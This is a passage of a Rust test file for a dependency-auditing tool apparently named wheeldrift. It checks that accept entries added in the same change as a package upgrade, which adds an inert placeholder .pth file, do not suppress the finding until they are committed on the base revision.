        .args(["-c", "user.name=t", "-c", "user.email=t@example.invalid"])
        .args(["-c", "commit.gpgsign=false"])
        .args(args)
        .output()
        .unwrap()
        .status
        .success();
    assert!(ok, "git {args:?}");
}

/// A change that upgrades a package and adds the entry accepting the finding must still
/// fail by default; the entry counts only once it is on the base revision.
#[test]
fn lock_diff_does_not_apply_accept_entries_added_by_the_change() {
    let d = tempfile::tempdir().unwrap();
    let wheels = d.path().join("wheels");
    std::fs::create_dir(&wheels).unwrap();
    let old = build_wheel(&wheels, "demo", "1.0", &base(), None);
    let mut files = base();
    files.push(("demo_init.pth", b"import demo_placeholder\n".to_vec()));
    let bad = build_wheel(&wheels, "demo", "1.1", &files, None);
    let origin = serve_index(vec![old, bad]);

    let repo = d.path().join("repo");
    std::fs::create_dir(&repo).unwrap();
    let entry = "[[accept]]\npackage = \"demo\"\nrule = \"*\"\nreason = \"self-approved\"\n";
    git(&repo, &["init", "-q"]);
    std::fs::write(repo.join("requirements.txt"), "demo==1.0\n").unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "base"]);

    let run = |extra: &[&str]| {
        Command::new(env!("CARGO_BIN_EXE_wheeldrift"))
            .current_dir(&repo)
            .args(["lock-diff", "requirements.txt", "--base", "HEAD"])
            .arg("--index-url")
            .arg(format!("{origin}/simple"))
            .arg("--cache-dir")
            .arg(d.path().join("cache"))
            .args(extra)
            .output()
            .unwrap()
    };
    let err = |o: &std::process::Output| {
        format!(
            "{}{}",
            String::from_utf8_lossy(&o.stdout),
            String::from_utf8_lossy(&o.stderr)
        )
    };

    // The change upgrades the package and accepts its own finding.
    std::fs::write(repo.join("requirements.txt"), "demo==1.1\n").unwrap();
    std::fs::write(repo.join("wheeldrift.toml"), entry).unwrap();

    let out = run(&[]);
    assert_eq!(out.status.code(), Some(1), "{}", err(&out));
    assert!(err(&out).contains("1 accept entry in wheeldrift.toml added since HEAD not applied"));

    let out = run(&["--accept-from", "base"]);
    assert_eq!(out.status.code(), Some(1), "{}", err(&out));

    let out = run(&["--accept-from", "head"]);
    assert_eq!(out.status.code(), Some(0), "{}", err(&out));
    assert!(err(&out).contains("accepted by entries added to wheeldrift.toml in this change"));

    // Editing an entry that is on the base revision does not make it apply.
    std::fs::write(repo.join("requirements.txt"), "demo==1.0\n").unwrap();
    std::fs::write(
        repo.join("wheeldrift.toml"),
        entry.replace("\"*\"", "\"record.mismatch\""),
    )
    .unwrap();
    git(&repo, &["add", "."]);
    git(&repo, &["commit", "-q", "-m", "narrow entry"]);
    std::fs::write(repo.join("requirements.txt"), "demo==1.1\n").unwrap();
    std::fs::write(repo.join("wheeldrift.toml"), entry).unwrap();
    let out = run(&[]);
    assert_eq!(out.status.code(), Some(1), "{}", err(&out));

    // Once the entry itself is on the base revision, the upgrade passes.
    std::fs::write(repo.join("requirements.txt"), "demo==1.0\n").unwrap();
    git(&repo, &["add", "."]);
    git(
        &repo,
        &["commit", "-q", "-m", "accept entry, reviewed on its own"],
    );
    std::fs::write(repo.join("requirements.txt"), "demo==1.1\n").unwrap();
    let out = run(&[]);
    assert_eq!(out.status.code(), Some(0), "{}", err(&out));
    assert!(!err(&out).contains("not applied"));
}
